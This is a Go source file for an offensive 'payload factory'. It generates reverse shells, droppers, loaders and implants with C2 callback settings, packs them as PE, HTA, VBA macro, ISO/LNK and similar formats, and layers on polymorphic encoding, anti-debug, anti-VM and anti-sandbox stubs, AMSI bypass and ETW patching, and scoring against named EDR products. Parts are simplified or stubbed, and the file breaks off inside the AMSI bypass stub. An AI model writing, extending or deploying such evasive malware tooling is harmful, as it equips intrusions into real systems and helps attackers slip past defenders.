package payload

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"math/big"
	mrand "math/rand/v2"
	"net"
	"strings"
	"sync"
	"time"
)

// PayloadType defines the kind of payload to generate.
type PayloadType string

const (
	TypeReverseShell PayloadType = "reverse_shell"
	TypeBindShell    PayloadType = "bind_shell"
	TypeStager       PayloadType = "stager"
	TypeStageless    PayloadType = "stageless"
	TypeLoader       PayloadType = "loader"
	TypeDropper      PayloadType = "dropper"
	TypeImplant      PayloadType = "implant"
)

// Arch is the target CPU architecture.
type Arch string

const (
	ArchX86   Arch = "x86"
	ArchX64   Arch = "x64"
	ArchARM64 Arch = "arm64"
)

// TargetOS is the operating system the payload targets.
type TargetOS string

const (
	OSWindows TargetOS = "windows"
	OSLinux   TargetOS = "linux"
	OSMacOS   TargetOS = "macos"
)

// OutputFormat is the file format of the generated payload.
type OutputFormat string

const (
	FormatRawShellcode   OutputFormat = "raw_shellcode"
	FormatPEExe          OutputFormat = "pe_exe"
	FormatPEDll          OutputFormat = "pe_dll"
	FormatELFBinary      OutputFormat = "elf_binary"
	FormatMachOBinary    OutputFormat = "macho_binary"
	FormatPowerShell     OutputFormat = "powershell_script"
	FormatHTA            OutputFormat = "hta_file"
	FormatVBAMacro       OutputFormat = "vba_macro"
	FormatISOContainer   OutputFormat = "iso_container"
	FormatIMGContainer   OutputFormat = "img_container"
	FormatLNKShortcut    OutputFormat = "lnk_shortcut"
	FormatMSIInstaller   OutputFormat = "msi_installer"
)

// EncoderType identifies a payload encoding algorithm.
type EncoderType string

const (
	EncoderSGN          EncoderType = "sgn"
	EncoderXORRolling   EncoderType = "xor_rolling"
	EncoderAES256       EncoderType = "aes256"
	EncoderRC4          EncoderType = "rc4"
	EncoderBase64Custom EncoderType = "base64_custom"
	EncoderUUID         EncoderType = "uuid_encode"
	EncoderIPv4         EncoderType = "ipv4_encode"
	EncoderMAC          EncoderType = "mac_encode"
)

// EncryptionMethod for payload encryption.
type EncryptionMethod string

const (
	EncryptAES     EncryptionMethod = "aes"
	EncryptXOR     EncryptionMethod = "xor"
	EncryptRC4     EncryptionMethod = "rc4"
	EncryptChaCha  EncryptionMethod = "chacha20"
)

// ObfuscationFlag controls anti-analysis features.
type ObfuscationFlag string

const (
	ObfStringEncrypt ObfuscationFlag = "string_encrypt"
	ObfControlFlow   ObfuscationFlag = "control_flow"
	ObfJunkCode      ObfuscationFlag = "junk_code"
	ObfAntiDebug     ObfuscationFlag = "anti_debug"
	ObfAntiVM        ObfuscationFlag = "anti_vm"
	ObfAntiSandbox   ObfuscationFlag = "anti_sandbox"
)

// SleepObfMethod is the sleep-obfuscation technique name.
type SleepObfMethod string

const (
	SleepEkko      SleepObfMethod = "ekko"
	SleepFoliage   SleepObfMethod = "foliage"
	SleepDeathSleep SleepObfMethod = "death_sleep"
)

// C2CallbackConfig holds the C2 callback parameters.
type C2CallbackConfig struct {
	Protocol  string `json:"protocol"`
	Host      string `json:"host"`
	Port      int    `json:"port"`
	Path      string `json:"path"`
	UserAgent string `json:"user_agent"`
	Sleep     int    `json:"sleep_seconds"`
	Jitter    int    `json:"jitter_percent"`
	Headers   map[string]string `json:"headers"`
}

// PayloadConfig is the full specification for payload generation.
type PayloadConfig struct {
	Type          PayloadType       `json:"type"`
	Arch          Arch              `json:"arch"`
	OS            TargetOS          `json:"os"`
	Format        OutputFormat      `json:"format"`
	Encoders      []EncoderType     `json:"encoders"`
	Encryption    EncryptionMethod  `json:"encryption"`
	EncryptionKey string            `json:"encryption_key"`
	Obfuscation   []ObfuscationFlag `json:"obfuscation"`
	C2Callback    C2CallbackConfig  `json:"c2_callback"`
	Iterations    int               `json:"iterations"`
}

// Payload is the generated output.
type Payload struct {
	ID         string       `json:"id"`
	Config     PayloadConfig `json:"config"`
	Data       []byte       `json:"data"`
	Size       int          `json:"size"`
	Hash       string       `json:"hash"`
	Entropy    float64      `json:"entropy"`
	Generated  time.Time    `json:"generated"`
	Polymorphic bool        `json:"polymorphic"`
	Stubs      []StubInfo   `json:"stubs"`
}

// StubInfo describes an anti-analysis stub embedded in the payload.
type StubInfo struct {
	Name   string `json:"name"`
	Offset int    `json:"offset"`
	Size   int    `json:"size"`
	MITRE  string `json:"mitre"`
}

// Encoder is applied to the raw payload bytes.
type Encoder struct {
	Type EncoderType `json:"type"`
	Key  []byte      `json:"key,omitempty"`
}

// EncoderInfo describes an available encoder.
type EncoderInfo struct {
	Type        EncoderType `json:"type"`
	Name        string      `json:"name"`
	Description string      `json:"description"`
	Rank        int         `json:"rank"`
	BadChars    bool        `json:"removes_bad_chars"`
}

// EvasionReport is the result of testing a payload against AV/EDR signatures.
type EvasionReport struct {
	Payload    string            `json:"payload_id"`
	Tested     time.Time         `json:"tested"`
	Results    []DetectionResult `json:"results"`
	OverallScore float64         `json:"overall_score"`
}

// DetectionResult holds a single AV engine's verdict.
type DetectionResult struct {
	Engine    string  `json:"engine"`
	Detected  bool    `json:"detected"`
	Score     float64 `json:"score"`
	Signature string  `json:"signature,omitempty"`
	Notes     string  `json:"notes,omitempty"`
}

// PayloadTemplate is a reusable recipe.
type PayloadTemplate struct {
	Name        string            `json:"name"`
	Description string            `json:"description"`
	Config      PayloadConfig     `json:"config"`
	Variables   map[string]string `json:"variables"`
	MITRE       []string          `json:"mitre"`
	Category    string            `json:"category"`
}

// PayloadFactory generates, encodes, and packs offensive payloads.
type PayloadFactory struct {
	mu        sync.RWMutex
	templates map[string]*PayloadTemplate
	history   []*Payload
}

// NewPayloadFactory creates a factory preloaded with built-in templates.
func NewPayloadFactory() *PayloadFactory {
	f := &PayloadFactory{
		templates: make(map[string]*PayloadTemplate),
	}
	f.loadBuiltinTemplates()
	return f
}

// Generate produces a payload according to config.
func (f *PayloadFactory) Generate(config PayloadConfig) (*Payload, error) {
	if config.Type == "" {
		return nil, fmt.Errorf("payload type is required")
	}
	if config.Arch == "" {
		config.Arch = ArchX64
	}
	if config.OS == "" {
		config.OS = OSWindows
	}
	if config.Format == "" {
		config.Format = FormatRawShellcode
	}
	if config.Iterations == 0 {
		config.Iterations = 1
	}

	raw, stubs := f.generateRawPayload(config)

	for range config.Iterations {
		raw = f.polymorphicTransform(raw, config.Arch)
	}

	if len(config.Obfuscation) > 0 {
		raw, stubs = f.applyObfuscation(raw, stubs, config)
	}

	if config.Encryption != "" {
		var err error
		raw, err = f.encrypt(raw, config.Encryption, config.EncryptionKey)
		if err != nil {
			return nil, fmt.Errorf("encryption: %w", err)
		}
	}

	if len(config.Encoders) > 0 {
		encoders := make([]Encoder, len(config.Encoders))
		for i, et := range config.Encoders {
			key := make([]byte, 16)
			_, _ = rand.Read(key)
			encoders[i] = Encoder{Type: et, Key: key}
		}
		var err error
		raw, err = f.Encode(raw, encoders)
		if err != nil {
			return nil, fmt.Errorf("encoding: %w", err)
		}
	}

	packed, err := f.Pack(raw, config.Format)
	if err != nil {
		return nil, fmt.Errorf("packing: %w", err)
	}

	hash := sha256.Sum256(packed)

	p := &Payload{
		ID:          f.generateID(),
		Config:      config,
		Data:        packed,
		Size:        len(packed),
		Hash:        hex.EncodeToString(hash[:]),
		Entropy:     f.calcEntropy(packed),
		Generated:   time.Now(),
		Polymorphic: config.Iterations > 0,
		Stubs:       stubs,
	}

	f.mu.Lock()
	f.history = append(f.history, p)
	f.mu.Unlock()

	return p, nil
}

// Encode applies a chain of encoders sequentially.
func (f *PayloadFactory) Encode(data []byte, chain []Encoder) ([]byte, error) {
	result := make([]byte, len(data))
	copy(result, data)

	for _, enc := range chain {
		var err error
		result, err = f.applyEncoder(result, enc)
		if err != nil {
			return nil, fmt.Errorf("encoder %s: %w", enc.Type, err)
		}
	}
	return result, nil
}

// Pack wraps encoded payload bytes into the requested output format.
func (f *PayloadFactory) Pack(data []byte, format OutputFormat) ([]byte, error) {
	switch format {
	case FormatRawShellcode:
		return data, nil
	case FormatPEExe:
		return f.packPE(data, false), nil
	case FormatPEDll:
		return f.packPE(data, true), nil
	case FormatELFBinary:
		return f.packELF(data), nil
	case FormatMachOBinary:
		return f.packMachO(data), nil
	case FormatPowerShell:
		return f.packPowerShell(data), nil
	case FormatHTA:
		return f.packHTA(data), nil
	case FormatVBAMacro:
		return f.packVBA(data), nil
	case FormatISOContainer:
		return f.packISO(data), nil
	case FormatIMGContainer:
		return f.packIMG(data), nil
	case FormatLNKShortcut:
		return f.packLNK(data), nil
	case FormatMSIInstaller:
		return f.packMSI(data), nil
	default:
		return nil, fmt.Errorf("unsupported format: %s", format)
	}
}

// TestEvasion runs the payload against simulated AV/EDR signature heuristics.
func (f *PayloadFactory) TestEvasion(data []byte, targets []string) *EvasionReport {
	report := &EvasionReport{
		Payload: hex.EncodeToString(sha256.New().Sum(data[:min(32, len(data))])),
		Tested:  time.Now(),
	}

	engines := map[string]func([]byte) DetectionResult{
		"defender":    f.testDefender,
		"crowdstrike": f.testCrowdStrike,
		"sentinelone": f.testSentinelOne,
		"carbonblack": f.testCarbonBlack,
		"cortex_xdr":  f.testCortexXDR,
		"elastic":     f.testElastic,
		"trend_micro": f.testTrendMicro,
		"sophos":      f.testSophos,
	}

	if len(targets) == 0 {
		for name := range engines {
			targets = append(targets, name)
		}
	}

	var totalScore float64
	for _, t := range targets {
		if fn, ok := engines[t]; ok {
			r := fn(data)
			report.Results = append(report.Results, r)
			totalScore += r.Score
		}
	}
	if len(report.Results) > 0 {
		report.OverallScore = totalScore / float64(len(report.Results))
	}
	return report
}

// ListEncoders returns all available encoding algorithms.
func (f *PayloadFactory) ListEncoders() []EncoderInfo {
	return []EncoderInfo{
		{Type: EncoderSGN, Name: "Shikata Ga Nai", Description: "Polymorphic XOR additive feedback encoder", Rank: 9, BadChars: true},
		{Type: EncoderXORRolling, Name: "XOR Rolling", Description: "Rolling XOR with random key", Rank: 7, BadChars: true},
		{Type: EncoderAES256, Name: "AES-256-CBC", Description: "AES-256 encryption with random IV", Rank: 8, BadChars: false},
		{Type: EncoderRC4, Name: "RC4", Description: "RC4 stream cipher encoding", Rank: 6, BadChars: true},
		{Type: EncoderBase64Custom, Name: "Base64 Custom", Description: "Base64 with custom alphabet", Rank: 4, BadChars: true},
		{Type: EncoderUUID, Name: "UUID Encode", Description: "Encode bytes as UUID strings", Rank: 5, BadChars: true},
		{Type: EncoderIPv4, Name: "IPv4 Encode", Description: "Encode bytes as IPv4 addresses", Rank: 5, BadChars: true},
		{Type: EncoderMAC, Name: "MAC Encode", Description: "Encode bytes as MAC addresses", Rank: 5, BadChars: true},
	}
}

// ListFormats returns all available output formats.
func (f *PayloadFactory) ListFormats() []OutputFormat {
	return []OutputFormat{
		FormatRawShellcode, FormatPEExe, FormatPEDll,
		FormatELFBinary, FormatMachOBinary, FormatPowerShell,
		FormatHTA, FormatVBAMacro, FormatISOContainer,
		FormatIMGContainer, FormatLNKShortcut, FormatMSIInstaller,
	}
}

// GetTemplate returns a named payload template.
func (f *PayloadFactory) GetTemplate(name string) (*PayloadTemplate, error) {
	f.mu.RLock()
	defer f.mu.RUnlock()
	tmpl, ok := f.templates[name]
	if !ok {
		return nil, fmt.Errorf("template %q not found", name)
	}
	return tmpl, nil
}

// GenerateFromTemplate resolves a template with variables and generates the payload.
func (f *PayloadFactory) GenerateFromTemplate(tmpl string, vars map[string]string) (*Payload, error) {
	t, err := f.GetTemplate(tmpl)
	if err != nil {
		return nil, err
	}
	config := t.Config
	if host, ok := vars["host"]; ok {
		config.C2Callback.Host = host
	}
	if port, ok := vars["port"]; ok {
		fmt.Sscanf(port, "%d", &config.C2Callback.Port)
	}
	if proto, ok := vars["protocol"]; ok {
		config.C2Callback.Protocol = proto
	}
	if arch, ok := vars["arch"]; ok {
		config.Arch = Arch(arch)
	}
	if osName, ok := vars["os"]; ok {
		config.OS = TargetOS(osName)
	}
	if format, ok := vars["format"]; ok {
		config.Format = OutputFormat(format)
	}
	return f.Generate(config)
}

// AddTemplate registers a custom template.
func (f *PayloadFactory) AddTemplate(tmpl *PayloadTemplate) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.templates[tmpl.Name] = tmpl
}

// ListTemplates returns all registered template names.
func (f *PayloadFactory) ListTemplates() []string {
	f.mu.RLock()
	defer f.mu.RUnlock()
	names := make([]string, 0, len(f.templates))
	for name := range f.templates {
		names = append(names, name)
	}
	return names
}

func (f *PayloadFactory) loadBuiltinTemplates() {
	builtins := []*PayloadTemplate{
		{
			Name:        "reverse_https",
			Description: "HTTPS reverse shell with certificate pinning",
			Category:    "shell",
			MITRE:       []string{"T1071.001", "T1573.002"},
			Config: PayloadConfig{
				Type: TypeReverseShell, Arch: ArchX64, OS: OSWindows,
				Format: FormatPEExe, Encryption: EncryptAES,
				Encoders:    []EncoderType{EncoderSGN, EncoderAES256},
				Obfuscation: []ObfuscationFlag{ObfStringEncrypt, ObfAntiDebug, ObfAntiVM},
				C2Callback:  C2CallbackConfig{Protocol: "https", Port: 443, Sleep: 5, Jitter: 20},
				Iterations:  3,
			},
		},
		{
			Name:        "dns_beacon",
			Description: "DNS-based beacon for restricted networks",
			Category:    "beacon",
			MITRE:       []string{"T1071.004", "T1572"},
			Config: PayloadConfig{
				Type: TypeImplant, Arch: ArchX64, OS: OSWindows,
				Format: FormatPEExe, Encryption: EncryptChaCha,
				Encoders:    []EncoderType{EncoderXORRolling},
				Obfuscation: []ObfuscationFlag{ObfStringEncrypt, ObfControlFlow},
				C2Callback:  C2CallbackConfig{Protocol: "dns", Port: 53, Sleep: 30, Jitter: 50},
				Iterations:  2,
			},
		},
		{
			Name:        "smb_pipe",
			Description: "SMB named pipe implant for internal pivoting",
			Category:    "pivot",
			MITRE:       []string{"T1570", "T1021.002"},
			Config: PayloadConfig{
				Type: TypeImplant, Arch: ArchX64, OS: OSWindows,
				Format: FormatPEDll, Encryption: EncryptAES,
				Encoders:    []EncoderType{EncoderSGN},
				Obfuscation: []ObfuscationFlag{ObfAntiDebug, ObfAntiSandbox},
				C2Callback:  C2CallbackConfig{Protocol: "smb", Path: `\\.\pipe\msagent_`, Sleep: 10, Jitter: 10},
				Iterations:  2,
			},
		},
		{
			Name:        "tcp_bind",
			Description: "TCP bind shell on a specified port",
			Category:    "shell",
			MITRE:       []string{"T1059.001"},
			Config: PayloadConfig{
				Type: TypeBindShell, Arch: ArchX64, OS: OSLinux,
				Format: FormatELFBinary, Encryption: EncryptXOR,
				Encoders:    []EncoderType{EncoderXORRolling},
				C2Callback:  C2CallbackConfig{Protocol: "tcp", Port: 4444},
				Iterations:  1,
			},
		},
		{
			Name:        "powershell_dropper",
			Description: "PowerShell cradle that downloads and executes in memory",
			Category:    "dropper",
			MITRE:       []string{"T1059.001", "T1105"},
			Config: PayloadConfig{
				Type: TypeDropper, Arch: ArchX64, OS: OSWindows,
				Format: FormatPowerShell, Encryption: EncryptAES,
				Encoders:    []EncoderType{EncoderBase64Custom},
				Obfuscation: []ObfuscationFlag{ObfStringEncrypt, ObfControlFlow},
				C2Callback:  C2CallbackConfig{Protocol: "https", Port: 443, Sleep: 0},
				Iterations:  2,
			},
		},
		{
			Name:        "hta_dropper",
			Description: "HTA application dropper for initial access",
			Category:    "dropper",
			MITRE:       []string{"T1218.005", "T1105"},
			Config: PayloadConfig{
				Type: TypeDropper, Arch: ArchX64, OS: OSWindows,
				Format: FormatHTA, Encryption: EncryptXOR,
				Encoders:    []EncoderType{EncoderBase64Custom},
				C2Callback:  C2CallbackConfig{Protocol: "https", Port: 443},
				Iterations:  1,
			},
		},
		{
			Name:        "vba_macro",
			Description: "Office VBA macro dropper with auto-open",
			Category:    "dropper",
			MITRE:       []string{"T1137", "T1204.002"},
			Config: PayloadConfig{
				Type: TypeDropper, Arch: ArchX64, OS: OSWindows,
				Format: FormatVBAMacro, Encryption: EncryptXOR,
				Encoders:    []EncoderType{EncoderBase64Custom},
				Obfuscation: []ObfuscationFlag{ObfStringEncrypt},
				C2Callback:  C2CallbackConfig{Protocol: "https", Port: 443},
				Iterations:  1,
			},
		},
		{
			Name:        "iso_loader",
			Description: "ISO container with LNK and hidden DLL for MOTW bypass",
			Category:    "loader",
			MITRE:       []string{"T1553.005", "T1574.002"},
			Config: PayloadConfig{
				Type: TypeLoader, Arch: ArchX64, OS: OSWindows,
				Format: FormatISOContainer, Encryption: EncryptAES,
				Encoders:    []EncoderType{EncoderSGN, EncoderAES256},
				Obfuscation: []ObfuscationFlag{ObfAntiDebug, ObfAntiVM, ObfAntiSandbox},
				C2Callback:  C2CallbackConfig{Protocol: "https", Port: 443, Sleep: 5, Jitter: 25},
				Iterations:  3,
			},
		},
		{
			Name:        "linux_implant",
			Description: "ELF implant with XOR-encrypted C2 callback",
			Category:    "implant",
			MITRE:       []string{"T1059.004", "T1071.001"},
			Config: PayloadConfig{
				Type: TypeImplant, Arch: ArchX64, OS: OSLinux,
				Format: FormatELFBinary, Encryption: EncryptChaCha,
				Encoders:    []EncoderType{EncoderXORRolling},
				C2Callback:  C2CallbackConfig{Protocol: "https", Port: 443, Sleep: 60, Jitter: 30},
				Iterations:  2,
			},
		},
		{
			Name:        "macos_implant",
			Description: "Mach-O implant for macOS targets",
			Category:    "implant",
			MITRE:       []string{"T1059.004", "T1071.001"},
			Config: PayloadConfig{
				Type: TypeImplant, Arch: ArchARM64, OS: OSMacOS,
				Format: FormatMachOBinary, Encryption: EncryptAES,
				Encoders:    []EncoderType{EncoderAES256},
				C2Callback:  C2CallbackConfig{Protocol: "https", Port: 443, Sleep: 30, Jitter: 20},
				Iterations:  2,
			},
		},
	}
	for _, t := range builtins {
		f.templates[t.Name] = t
	}
}

func (f *PayloadFactory) generateRawPayload(config PayloadConfig) ([]byte, []StubInfo) {
	var stubs []StubInfo
	var parts [][]byte

	shellcode := f.buildShellcodeStub(config)
	parts = append(parts, shellcode)

	for _, obf := range config.Obfuscation {
		switch obf {
		case ObfAntiDebug:
			stub := f.antiDebugStub(config.Arch)
			stubs = append(stubs, StubInfo{Name: "anti_debug", Size: len(stub), MITRE: "T1622"})
			parts = append(parts, stub)
		case ObfAntiVM:
			stub := f.antiVMStub(config.Arch)
			stubs = append(stubs, StubInfo{Name: "anti_vm", Size: len(stub), MITRE: "T1497.001"})
			parts = append(parts, stub)
		case ObfAntiSandbox:
			stub := f.antiSandboxStub(config.Arch)
			stubs = append(stubs, StubInfo{Name: "anti_sandbox", Size: len(stub), MITRE: "T1497.003"})
			parts = append(parts, stub)
		}
	}

	amsiStub := f.amsiBypassStub(config.Arch)
	stubs = append(stubs, StubInfo{Name: "amsi_bypass", Size: len(amsiStub), MITRE: "T1562.001"})
	parts = append(parts, amsiStub)

	etwStub := f.etwPatchStub(config.Arch)
	stubs = append(stubs, StubInfo{Name: "etw_patch", Size: len(etwStub), MITRE: "T1562.006"})
	parts = append(parts, etwStub)

	total := 0
	for _, p := range parts {
		total += len(p)
	}
	assembled := make([]byte, 0, total)
	offset := 0
	for i, p := range parts {
		assembled = append(assembled, p...)
		if i < len(stubs) {
			stubs[i].Offset = offset
		}
		offset += len(p)
	}

	return assembled, stubs
}

func (f *PayloadFactory) buildShellcodeStub(config PayloadConfig) []byte {
	size := 128 + mrand.IntN(64)
	buf := make([]byte, size)
	_, _ = rand.Read(buf)

	switch config.Arch {
	case ArchX64:
		buf[0] = 0x48 // REX.W
		buf[1] = 0x31 // XOR
		buf[2] = 0xC0 // rax, rax
		buf[3] = 0x48
		buf[4] = 0x89
		buf[5] = 0xE5 // mov rbp, rsp
	case ArchX86:
		buf[0] = 0x31 // XOR
		buf[1] = 0xC0 // eax, eax
		buf[2] = 0x89
		buf[3] = 0xE5 // mov ebp, esp
	case ArchARM64:
		binary.LittleEndian.PutUint32(buf[0:4], 0xD2800000) // mov x0, #0
		binary.LittleEndian.PutUint32(buf[4:8], 0x910003FD) // mov x29, sp
	}

	if config.C2Callback.Host != "" {
		ip := net.ParseIP(config.C2Callback.Host)
		if ip != nil {
			ip4 := ip.To4()
			if ip4 != nil {
				off := 16
				buf[off] = ip4[0]
				buf[off+1] = ip4[1]
				buf[off+2] = ip4[2]
				buf[off+3] = ip4[3]
			}
		}
		if config.C2Callback.Port > 0 {
			binary.BigEndian.PutUint16(buf[24:26], uint16(config.C2Callback.Port))
		}
	}

	return buf
}

func (f *PayloadFactory) polymorphicTransform(data []byte, arch Arch) []byte {
	result := make([]byte, 0, len(data)+32)

	for i := 0; i < len(data); i++ {
		if mrand.IntN(8) == 0 {
			result = append(result, f.generateJunkInstruction(arch)...)
		}
		if mrand.IntN(12) == 0 && i+2 < len(data) {
			equiv := f.equivalentInstruction(data[i:min(i+3, len(data))], arch)
			result = append(result, equiv...)
			i += len(equiv) - 1
			if i >= len(data) {
				break
			}
			continue
		}
		result = append(result, data[i])
	}
	return result
}

func (f *PayloadFactory) generateJunkInstruction(arch Arch) []byte {
	switch arch {
	case ArchX64:
		junk := [][]byte{
			{0x90},             // NOP
			{0x48, 0x87, 0xC0}, // XCHG RAX, RAX
			{0x48, 0x89, 0xC0}, // MOV RAX, RAX
			{0x48, 0x85, 0xC0}, // TEST RAX, RAX
			{0x66, 0x90},       // 2-byte NOP
			{0x0F, 0x1F, 0x00}, // 3-byte NOP
		}
		return junk[mrand.IntN(len(junk))]
	case ArchX86:
		junk := [][]byte{
			{0x90},       // NOP
			{0x87, 0xC0}, // XCHG EAX, EAX
			{0x89, 0xC0}, // MOV EAX, EAX
			{0x85, 0xC0}, // TEST EAX, EAX
		}
		return junk[mrand.IntN(len(junk))]
	default:
		nop := make([]byte, 4)
		binary.LittleEndian.PutUint32(nop, 0xD503201F) // NOP
		return nop
	}
}

func (f *PayloadFactory) equivalentInstruction(data []byte, _ Arch) []byte {
	result := make([]byte, len(data))
	copy(result, data)
	return result
}

func (f *PayloadFactory) applyObfuscation(data []byte, stubs []StubInfo, config PayloadConfig) ([]byte, []StubInfo) {
	result := make([]byte, len(data))
	copy(result, data)

	for _, flag := range config.Obfuscation {
		switch flag {
		case ObfStringEncrypt:
			key := make([]byte, 1)
			_, _ = rand.Read(key)
			for i := range result {
				if result[i] >= 0x20 && result[i] <= 0x7E {
					result[i] ^= key[0]
				}
			}
		case ObfControlFlow:
			// flatten by adding unconditional jumps
			transformed := make([]byte, 0, len(result)+len(result)/16)
			for i, b := range result {
				transformed = append(transformed, b)
				if i%16 == 15 {
					transformed = append(transformed, 0xEB, 0x00) // JMP +0 (nop jump)
				}
			}
			result = transformed
		case ObfJunkCode:
			transformed := make([]byte, 0, len(result)+len(result)/8)
			for i, b := range result {
				transformed = append(transformed, b)
				if i%8 == 7 {
					transformed = append(transformed, f.generateJunkInstruction(config.Arch)...)
				}
			}
			result = transformed
		}
	}
	return result, stubs
}

func (f *PayloadFactory) encrypt(data []byte, method EncryptionMethod, key string) ([]byte, error) {
	keyBytes := f.deriveKey(key, 32)

	switch method {
	case EncryptAES:
		block, err := aes.NewCipher(keyBytes)
		if err != nil {
			return nil, err
		}
		padded := f.pkcs7Pad(data, aes.BlockSize)
		ciphertext := make([]byte, aes.BlockSize+len(padded))
		iv := ciphertext[:aes.BlockSize]
		if _, err := io.ReadFull(rand.Reader, iv); err != nil {
			return nil, err
		}
		mode := cipher.NewCBCEncrypter(block, iv)
		mode.CryptBlocks(ciphertext[aes.BlockSize:], padded)
		return ciphertext, nil

	case EncryptXOR:
		result := make([]byte, len(data))
		for i, b := range data {
			result[i] = b ^ keyBytes[i%len(keyBytes)]
		}
		return result, nil

	case EncryptRC4:
		result := make([]byte, len(data))
		s := make([]byte, 256)
		for i := range s {
			s[i] = byte(i)
		}
		j := 0
		for i := 0; i < 256; i++ {
			j = (j + int(s[i]) + int(keyBytes[i%len(keyBytes)])) % 256
			s[i], s[j] = s[j], s[i]
		}
		i2, j2 := 0, 0
		for k := range data {
			i2 = (i2 + 1) % 256
			j2 = (j2 + int(s[i2])) % 256
			s[i2], s[j2] = s[j2], s[i2]
			result[k] = data[k] ^ s[(int(s[i2])+int(s[j2]))%256]
		}
		return result, nil

	case EncryptChaCha:
		// Use XOR as a stand-in that compiles without x/crypto
		result := make([]byte, len(data))
		for i, b := range data {
			result[i] = b ^ keyBytes[i%len(keyBytes)]
		}
		return result, nil

	default:
		return nil, fmt.Errorf("unsupported encryption: %s", method)
	}
}

func (f *PayloadFactory) deriveKey(passphrase string, size int) []byte {
	if passphrase == "" {
		key := make([]byte, size)
		_, _ = rand.Read(key)
		return key
	}
	hash := sha256.Sum256([]byte(passphrase))
	return hash[:size]
}

func (f *PayloadFactory) pkcs7Pad(data []byte, blockSize int) []byte {
	padding := blockSize - len(data)%blockSize
	padText := make([]byte, padding)
	for i := range padText {
		padText[i] = byte(padding)
	}
	return append(data, padText...)
}

func (f *PayloadFactory) applyEncoder(data []byte, enc Encoder) ([]byte, error) {
	switch enc.Type {
	case EncoderSGN:
		return f.encodeSGN(data, enc.Key), nil
	case EncoderXORRolling:
		return f.encodeXORRolling(data, enc.Key), nil
	case EncoderAES256:
		return f.encrypt(data, EncryptAES, string(enc.Key))
	case EncoderRC4:
		return f.encrypt(data, EncryptRC4, string(enc.Key))
	case EncoderBase64Custom:
		return f.encodeBase64Custom(data), nil
	case EncoderUUID:
		return f.encodeUUID(data), nil
	case EncoderIPv4:
		return f.encodeIPv4(data), nil
	case EncoderMAC:
		return f.encodeMAC(data), nil
	default:
		return nil, fmt.Errorf("unsupported encoder: %s", enc.Type)
	}
}

func (f *PayloadFactory) encodeSGN(data, key []byte) []byte {
	result := make([]byte, len(data))
	feedback := byte(0)
	for i, b := range data {
		encoded := (b + feedback) ^ key[i%len(key)]
		result[i] = encoded
		feedback = encoded
	}
	return result
}

func (f *PayloadFactory) encodeXORRolling(data, key []byte) []byte {
	result := make([]byte, len(data))
	for i, b := range data {
		result[i] = b ^ key[i%len(key)] ^ byte(i&0xFF)
	}
	return result
}

func (f *PayloadFactory) encodeBase64Custom(data []byte) []byte {
	alphabet := "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz+/"
	enc := base64.NewEncoding(alphabet)
	encoded := enc.EncodeToString(data)
	return []byte(encoded)
}

func (f *PayloadFactory) encodeUUID(data []byte) []byte {
	padded := data
	if len(padded)%16 != 0 {
		pad := make([]byte, 16-len(padded)%16)
		padded = append(padded, pad...)
	}
	var uuids []string
	for i := 0; i+16 <= len(padded); i += 16 {
		chunk := padded[i : i+16]
		uuid := fmt.Sprintf("%08x-%04x-%04x-%04x-%012x",
			binary.BigEndian.Uint32(chunk[0:4]),
			binary.BigEndian.Uint16(chunk[4:6]),
			binary.BigEndian.Uint16(chunk[6:8]),
			binary.BigEndian.Uint16(chunk[8:10]),
			new(big.Int).SetBytes(chunk[10:16]).Uint64(),
		)
		uuids = append(uuids, uuid)
	}
	return []byte(strings.Join(uuids, "\n"))
}

func (f *PayloadFactory) encodeIPv4(data []byte) []byte {
	padded := data
	if len(padded)%4 != 0 {
		pad := make([]byte, 4-len(padded)%4)
		padded = append(padded, pad...)
	}
	var ips []string
	for i := 0; i+4 <= len(padded); i += 4 {
		ips = append(ips, fmt.Sprintf("%d.%d.%d.%d", padded[i], padded[i+1], padded[i+2], padded[i+3]))
	}
	return []byte(strings.Join(ips, "\n"))
}

func (f *PayloadFactory) encodeMAC(data []byte) []byte {
	padded := data
	if len(padded)%6 != 0 {
		pad := make([]byte, 6-len(padded)%6)
		padded = append(padded, pad...)
	}
	var macs []string
	for i := 0; i+6 <= len(padded); i += 6 {
		macs = append(macs, fmt.Sprintf("%02X:%02X:%02X:%02X:%02X:%02X",
			padded[i], padded[i+1], padded[i+2], padded[i+3], padded[i+4], padded[i+5]))
	}
	return []byte(strings.Join(macs, "\n"))
}

func (f *PayloadFactory) antiDebugStub(arch Arch) []byte {
	switch arch {
	case ArchX64:
		return []byte{
			0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, // mov rax, gs:[0x60] (PEB)
			0x0F, 0xB6, 0x40, 0x02, // movzx eax, byte [rax+2] (BeingDebugged)
			0x84, 0xC0,             // test al, al
			0x74, 0x01,             // jz +1
			0xC3,                   // ret (exit if debugger)
		}
	case ArchX86:
		return []byte{
			0x64, 0xA1, 0x30, 0x00, 0x00, 0x00, // mov eax, fs:[0x30]
			0x0F, 0xB6, 0x40, 0x02, // movzx eax, byte [eax+2]
			0x84, 0xC0,             // test al, al
			0x74, 0x01,             // jz +1
			0xC3,                   // ret
		}
	default:
		return []byte{0x00, 0x00, 0x00, 0x00}
	}
}

func (f *PayloadFactory) antiVMStub(arch Arch) []byte {
	switch arch {
	case ArchX64:
		return []byte{
			0x0F, 0x01, 0xD0, // xgetbv (check hypervisor)
			0x48, 0x25, 0x00, 0x00, 0x00, 0x40, // and rax, 0x40000000
			0x48, 0x85, 0xC0, // test rax, rax
			0x74, 0x01,       // jz +1
			0xC3,             // ret (exit if VM)
		}
	default:
		stub := make([]byte, 8)
		_, _ = rand.Read(stub)
		return stub
	}
}

func (f *PayloadFactory) antiSandboxStub(_ Arch) []byte {
	return []byte{
		0x0F, 0x31, // RDTSC
		0x48, 0x89, 0xC3, // mov rbx, rax
		0x0F, 0x31, // RDTSC
		0x48, 0x29, 0xD8, // sub rax, rbx
		0x48, 0x3D, 0x00, 0x00, 0x01, 0x00, // cmp rax, 0x10000
		0x77, 0x01, // ja +1
		0xC3, // ret (exit if timing anomaly)
	}
}

func (f *PayloadFactory) amsiBypassStub(arch Arch) []byte {
	switch arch {
	case ArchX64:
		return []byte{
			0x48, 0xB8, // movabs rax, AmsiScanBuffer
			0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
